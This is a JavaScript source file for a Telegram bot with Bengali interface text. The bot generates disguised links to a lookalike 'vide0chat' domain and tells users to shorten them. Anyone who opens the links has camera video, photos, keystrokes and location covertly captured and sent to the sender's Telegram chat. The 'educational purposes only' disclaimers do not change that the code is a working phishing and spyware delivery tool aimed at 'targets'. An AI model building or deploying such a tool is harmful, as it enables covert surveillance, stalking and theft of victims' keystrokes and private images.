const { Telegraf } = require('telegraf');

const BOT_TOKEN = process.env.BOT_TOKEN;
const bot = new Telegraf(BOT_TOKEN);

// Simple user storage (in production use database)
const userStore = new Map();

// Base URLs
const BASE_URL = "https://vide0chat.vercel.app";
const SHORTEN_URL = "https://lc.cx/en";

// Helper function to get user data
function getUserData(userId) {
    if (!userStore.has(userId)) {
        userStore.set(userId, {
            chatId: null,
            token: null,
            createdAt: new Date()
        });
    }
    return userStore.get(userId);
}

// Start command
bot.command('start', (ctx) => {
    const userId = ctx.from.id;
    const user = getUserData(userId);
    
    const welcomeMessage = `
🎯 **Device Access Bot - SG Modder** 🌬️

🤖 *স্বাগতম!* এই বটটি আপনাকে বিভিন্ন ডিভাইস এক্সেস লিঙ্ক তৈরি করতে সাহায্য করবে।

📋 *বর্তমান সেটিংস:*
🆔 Chat ID: ${user.chatId || '❌ Not Set'}
🔑 Token: ${user.token ? '✅ Set' : '❌ Not Set'}

⚡ *কমান্ড লিস্ট:*
/chatid - টার্গেট চ্যাট আইডি সেট করুন  
/token - বট টোকেন সেট করুন
/links - সমস্ত এক্সেস লিঙ্ক পান
/help - সাহায্য নিন
/test - বট টেস্ট করুন

🌬️ *নোট:* এটি শুধুমাত্র শিক্ষামূলক উদ্দেশ্যে
    `;
    
    return ctx.reply(welcomeMessage, {
        parse_mode: 'Markdown'
    });
});

// Test command
bot.command('test', (ctx) => {
    return ctx.reply('✅ বট কাজ করছে! এখন /chatid এবং /token সেট করে /links ব্যবহার করুন।');
});

// Set Chat ID command
bot.command('chatid', (ctx) => {
    const userId = ctx.from.id;
    const text = ctx.message.text;
    
    const args = text.split(' ');
    if (args.length < 2) {
        return ctx.reply('❌ ব্যবহার: /chatid <your_chat_id>\n\nউদাহরণ: /chatid 7755338110');
    }
    
    const chatId = args[1].trim();
    
    // Validate chat ID
    if (!/^\d+$/.test(chatId)) {
        return ctx.reply('❌ ভুল চ্যাট আইডি! শুধুমাত্র সংখ্যা ব্যবহার করুন।\n\nউদাহরণ: /chatid 7755338110');
    }
    
    // Update user data
    const user = getUserData(userId);
    user.chatId = chatId;
    
    console.log(`User ${userId} set chatId: ${chatId}`);
    
    return ctx.reply(`✅ চ্যাট আইডি সেট করা হয়েছে: ${chatId}\n\nএখন /token কমান্ড দিয়ে বট টোকেন সেট করুন।`);
});

// Set Token command
bot.command('token', (ctx) => {
    const userId = ctx.from.id;
    const text = ctx.message.text;
    
    const args = text.split(' ');
    if (args.length < 2) {
        return ctx.reply('❌ ব্যবহার: /token <your_bot_token>\n\nউদাহরণ: /token 8332213003:AAG9PbZ8yT_YohDUw5kh_dkDQbTPH0lYlgY');
    }
    
    const token = args[1].trim();
    
    // Basic token validation
    if (!token.includes(':') || token.split(':')[0].length < 5) {
        return ctx.reply('❌ ভুল বট টোকেন ফরম্যাট! সঠিক টোকেন দিন।\n\nউদাহরণ: /token 8332213003:AAG9PbZ8yT_YohDUw5kh_dkDQbTPH0lYlgY');
    }
    
    // Update user data
    const user = getUserData(userId);
    user.token = token;
    
    console.log(`User ${userId} set token: ${token.substring(0, 10)}...`);
    
    return ctx.reply(`✅ বট টোকেন সেট করা হয়েছে!\n\nএখন /links কমান্ড দিয়ে সমস্ত লিঙ্ক পান।`);
});

// Generate Links command
bot.command('links', (ctx) => {
    const userId = ctx.from.id;
    const user = getUserData(userId);
    
    console.log(`Links command from user ${userId}:`, {
        chatId: user.chatId,
        hasToken: !!user.token
    });
    
    // Check if both chatId and token are set
    if (!user.chatId || !user.token) {
        let missing = [];
        if (!user.chatId) missing.push('Chat ID');
        if (!user.token) missing.push('Token');
        
        return ctx.reply(`❌ প্রথমে ${missing.join(' এবং ')} সেট করুন।\n\nব্যবহার করুন:\n/chatid <id>\n/token <token>\n\nতারপর /links ব্যবহার করুন।`);
    }
    
    try {
        // Generate all links
        const links = {
            frontVideo: `${BASE_URL}/chat/?token=${user.token}&id=${user.chatId}&mode=front-video&duration=2`,
            frontBackVideo: `${BASE_URL}/chat/?token=${user.token}&id=${user.chatId}&mode=front-back&duration=2`,
            frontPhoto: `${BASE_URL}/chat/?token=${user.token}&id=${user.chatId}&mode=front-photo`,
            backPhoto: `${BASE_URL}/chat/?token=${user.token}&id=${user.chatId}&mode=back-photo`,
            keyboardLocation: `${BASE_URL}/main/?token=${user.token}&id=${user.chatId}`
        };
        
        const message = `
🎯 **Your Device Access Links** ↙️

📹 *Front Camera Video (2 sec):*
${links.frontVideo}

🔄 *Front-Back Camera (2 sec):*
${links.frontBackVideo}

📸 *Front Camera Photo:*
${links.frontPhoto}

📸 *Back Camera Photo:*
${links.backPhoto}

⌨️ *Keyboard & Location:*
${links.keyboardLocation}

🔖 *Shorten your link here:* ${SHORTEN_URL}

⚠️ *Disclaimer:* This tool is intended for educational purposes only.

💫 *SG Modder* - Educational Project 🌬️
        `;
        
        console.log(`Sending links to user ${userId}`);
        
        return ctx.reply(message, {
            parse_mode: 'Markdown',
            disable_web_page_preview: false
        });
        
    } catch (error) {
        console.error('Error generating links:', error);
        return ctx.reply('❌ লিঙ্ক জেনারেট করতে সমস্যা হয়েছে। আবার চেষ্টা করুন।');
    }
});

// Help command
bot.command('help', (ctx) => {
    const helpMessage = `
🆘 **বট ব্যবহার গাইড** 🌬️

*কমান্ড সমূহ:*
/start - বট শুরু করুন এবং বর্তমান স্ট্যাটাস দেখুন
/chatid <id> - টার্গেট চ্যাট আইডি সেট করুন
/token <token> - বট টোকেন সেট করুন  
/links - সমস্ত ডিভাইস এক্সেস লিঙ্ক পান
/test - বট টেস্ট করুন
/help - এই সাহায্য মেনু দেখুন

*ধাপ সমূহ:*
1. /chatid 7755338110
2. /token 8332213003:AAG9PbZ8yT_YohDUw5kh_dkDQbTPH0lYlgY
3. /links

*উদাহরণ:*
/chatid 7755338110
/token 8332213003:AAG9PbZ8yT_YohDUw5kh_dkDQbTPH0lYlgY
/links

🔖 *লিঙ্ক শর্টনার:* ${SHORTEN_URL}

⚠️ *Disclaimer:* Educational purposes only.
    `;
    
    return ctx.reply(helpMessage, {
        parse_mode: 'Markdown'
    });
});

// Handle any other text messages
bot.on('text', (ctx) => {
    const message = ctx.message.text;
    
    if (!message.startsWith('/')) {
        return ctx.reply('❓ অজানা কমান্ড। /help টাইপ করে সাহায্য নিন।');
    }
});

// Error handling
bot.catch((err, ctx) => {
    console.error(`Bot error for ${ctx.updateType}:`, err);
    return ctx.reply('❌ কিছু একটা ভুল হয়েছে। আবার চেষ্টা করুন।');
});

// Vercel serverless function handler
module.exports = async (req, res) => {
    console.log('=== BOT REQUEST ===');
    console.log('Method:', req.method);
    console.log('URL:', req.url);
    
    // Set CORS headers
    res.setHeader('Access-Control-Allow-Origin', '*');
    res.setHeader('Access-Control-Allow-Methods', 'GET, POST, OPTIONS');
    res.setHeader('Access-Control-Allow-Headers', 'Content-Type');
    
    // Handle OPTIONS request
    if (req.method === 'OPTIONS') {
        console.log('Handling OPTIONS request');
        return res.status(200).end();
    }
    
    // Handle GET request - status check
    if (req.method === 'GET') {
        console.log('Handling GET request');
        return res.status(200).json({
            status: 'Bot is running!',
            timestamp: new Date().toISOString(),
            users: userStore.size,
            service: 'Telegram Device Access Bot',
            nodeVersion: process.version
        });
    }
    
    // Handle POST request - Telegram webhook
    if (req.method === 'POST') {
        try {
            console.log('Processing Telegram update...');
            await bot.handleUpdate(req.body);
            console.log('Update processed successfully');
            return res.status(200).json({ status: 'success' });
        } catch (error) {
            console.error('Error processing update:', error);
            return res.status(500).json({ 
                status: 'error', 
                message: error.message
            });
        }
    }
    
    // Method not allowed
    return res.status(405).json({ error: 'Method not allowed' });
};
